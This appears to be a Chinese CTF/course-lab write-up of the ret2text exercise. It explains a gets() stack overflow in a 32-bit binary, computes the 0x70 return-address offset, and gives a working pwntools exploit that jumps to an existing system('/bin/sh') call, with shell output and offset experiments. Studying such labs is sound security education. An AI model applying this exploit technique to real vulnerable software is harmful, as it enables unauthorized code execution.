# ret2text

课程讲义《实验 2 讲解 2026》第 17～25 页，CTF-wiki basic-rop 的第一题。本题已在本机复现：利用 `main` 里 `gets` 的栈溢出覆盖返回地址，跳转到 `secure()` 内现成的 `system("/bin/sh")`，拿到 shell。

## 材料与样本

| 项目 | 记录 |
| --- | --- |
| 题目二进制 | [`ret2text`](ret2text)，9915 字节，与 CTF-wiki 上游样本大小一致 |
| SHA-256 | `edf54bc12bb24c98527541034f447569b432e49433f386ec066b9c8b9435e2c5` |
| 来源 | CTF-wiki basic-rop（讲义第 4 页列出的基础材料） |
| 编译信息 | GCC 4.8.4，`-m32 -g -fno-stack-protector`（读自 `.comment` 与调试信息） |
| 实验环境 | WSL2 Ubuntu 22.04.5，glibc 2.35，pwntools 4.15.1，ASLR 保持默认开启 |
| 原始输出 | 本地工作区 `evidence/logs/ret2text-20261127.log`（证据目录不进源码仓库） |

## 防护（checksec 原始输出）

```
[*] '.../labs/classroom/ret2text/ret2text'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
    Debuginfo:  Yes
```

- **No PIE**：代码段固定在 `0x08048000`，返回地址可以直接写成常量。
- **No canary**：`gets` 写穿栈帧时没有任何检测，能一路盖到返回地址。
- **NX enabled**：栈不可执行，塞 shellcode 没用；但程序自己的代码段可执行，可以“返回到已有代码”——这就是 ret2text。
- Partial RELRO 与本题无关（不涉及 GOT 改写）。

## 漏洞点：`main` 的 `gets`（0x08048648）

```asm
80486a7: lea    eax,[esp+0x1c]        ; buf
80486ab: mov    DWORD PTR [esp],eax
80486ae: call   8048460 <gets@plt>    ; 无长度上限
80486b3: ...
80486c4: leave
80486c5: ret                          ; 返回地址在此，由我们改写
```

源码里 `char buf[100]`，但 `gets` 不接收长度参数，输入多长就写多长。

## 目标：`secure()` 里现成的 `system("/bin/sh")`（0x0804863a）

```asm
804863a: mov  DWORD PTR [esp],0x8048763   ; 0x8048763 = "/bin/sh"
8048641: call 8048490 <system@plt>        ; system("/bin/sh")
```

**不能跳到 `secure` 开头（0x080485fd）**：开头先 `srand(time(NULL))`，再 `scanf("%d")` 与随机数比较，正常输入过不了这一关；直接跳到 0x0804863a 这 3 条指令最省事，参数已经压好，也不需要自己传参。

## 偏移：buf 到返回地址 0x70

`main` 的序言把栈强制 16 字节对齐，因此缓冲区并不在“ebp 减 100 字节”的位置：

```asm
8048648: push ebp
8048649: mov  ebp,esp
804864b: and  esp,0xfffffff0   ; 16 字节对齐
804864e: add  esp,0xffffff80   ; 再减 0x80
80486a7: lea  eax,[esp+0x1c]   ; buf = esp+0x1c
```

实测进入 `main` 时 `ebp ≡ 12 (mod 16)`，于是 `and` 后 `esp = ebp-0x0c`，`sub 0x80` 后 `esp = ebp-0x8c`，`buf = ebp-0x8c+0x1c = ebp-0x70`。

| 栈上位置 | 内容 | 距 buf 起点 |
| --- | --- | --- |
| ebp-0x70 ～ ebp-0x0d | `buf[100]` | 0x00 ～ 0x63 |
| ebp-0x0c ～ ebp-0x05 | 对齐填充 8 字节 | 0x64 ～ 0x6b |
| ebp-0x04 ～ ebp-0x01 | 保存的 ebp | 0x6c ～ 0x6f |
| ebp+0x00 ～ ebp+0x03 | 返回地址 | **0x70** |

所以 `payload = b'A'*0x70 + p32(0x0804863a)`。**不是 0x68**：`100 + 4 = 104` 只写到对齐填充区，程序会正常退出（见下节对照实验）。

复核方法（换 libc、换编译器后偏移可能变，必须实测）：

```bash
python3 -c "from pwn import *; open('/tmp/in','wb').write(cyclic(200))"
gdb -q ./ret2text
(gdb) run < /tmp/in
(gdb) info registers eip        # 形如 0x6161616c
(gdb) cyclic -l 0x6161616c      # 应得 112 = 0x70
```

## exploit.py

```python
from pwn import *
context(arch='i386', os='linux', log_level='info')

SYSTEM_SH = 0x0804863a        # secure()+0x3d: system("/bin/sh")
OFFSET    = 0x70

p = process('./ret2text')
p.recvuntil(b'anything?')
p.sendline(b'A' * OFFSET + p32(SYSTEM_SH))
p.interactive()
```

运行：`python3 exploit.py`，出现 `$` 后敲 `id` 即可。

## 实测结果

```
$ python3 exploit.py
[+] Starting local process './ret2text': pid 2855
[*] Switching to interactive mode
Maybe I will tell you next time !uid=1000(jyl1st) gid=1000(jyl1st) groups=1000(jyl1st),4(adm),...
```

对照实验（同一份二进制、同一条 payload，只改偏移）：

| 偏移 | 结果 | 说明 |
| --- | --- | --- |
| 0x68 | 正常退出（exit 0） | 只写到对齐填充区，返回地址没被动 |
| 0x6c | 段错误 | 只覆盖保存的 ebp，返回地址仍是原值 |
| **0x70** | **拿到 shell** | 返回地址被改成 0x0804863a |

shell 里 `exit` 之后进程会收到 SIGSEGV：`leave` 用被 `0x41414141` 覆盖的 ebp 恢复栈。shell 和命令都已经执行完，属预期现象。

## 输入边界与控制流完整性

- **输入边界**：`gets` 完全不检查长度，`buf` 只有 100 字节却接受任意长输入；这是漏洞的根因，和编译选项无关。
- **控制流完整性**：程序没有 canary、没有 PIE，NX 只让栈不可执行，挡不住“改写返回地址跳回既有代码”。NX 与输入长度检查解决的是两个不同问题，不能互相替代。
- 本题的劫持只跳到一条已经存在的 `system("/bin/sh")` 调用链，不注入任何新代码，所以 NX 开启时仍然成立。

## 证据

| 文件 | 内容 |
| --- | --- |
| [`screenshots/ret2text_01_checksec.png`](screenshots/ret2text_01_checksec.png) | `checksec ./ret2text` 的七项防护（No canary / NX / No PIE） |
| [`screenshots/ret2text_02_vuln_and_gadget_1.png`](screenshots/ret2text_02_vuln_and_gadget_1.png) | `main` 反汇编：`and esp,-16`、`sub 0x80`、`lea eax,[esp+0x1c]` 到 `call gets@plt` |
| [`screenshots/ret2text_02_vuln_and_gadget_2.png`](screenshots/ret2text_02_vuln_and_gadget_2.png) | `secure` 反汇编：`0x804863a` 压 `/bin/sh`、`call system@plt` |
| [`screenshots/ret2text_03_cyclic.png`](screenshots/ret2text_03_cyclic.png) | cyclic 崩溃在 `0x62616164`，`cyclic -l` 反查得 112 |
| [`screenshots/ret2text_04_payload.png`](screenshots/ret2text_04_payload.png) | `exploit.py` 的 `SYSTEM_SH`、`OFFSET`、`sendline` |
| [`screenshots/ret2text_05_shell.png`](screenshots/ret2text_05_shell.png) | `python3 exploit.py` 后 `id`、`whoami`、`ls` 的输出 |
| [`screenshots/ret2text_06_file_and_gnustack.png`](screenshots/ret2text_06_file_and_gnustack.png) | `file`、SHA-256 与 `readelf -l`：ELF32、`GNU_STACK` 仅 RW（佐证 NX） |

终端原始记录保存在工作区（不进仓库）：`evidence/logs/ret2text-20261127.log`。

## 局限

- 写死地址依赖 `No PIE`；若开启 PIE，需要先泄露代码基址。
- 0x70 这个偏移由 glibc 调用 `main` 时的栈对齐决定，换发行版或重新编译都可能变化，不能跨题、跨版本照抄。
- 只在本机 WSL 验证，未对远程环境复现。
- `system()` 返回后进程崩溃，属正常收尾，不影响“拿到 shell”这一结论。
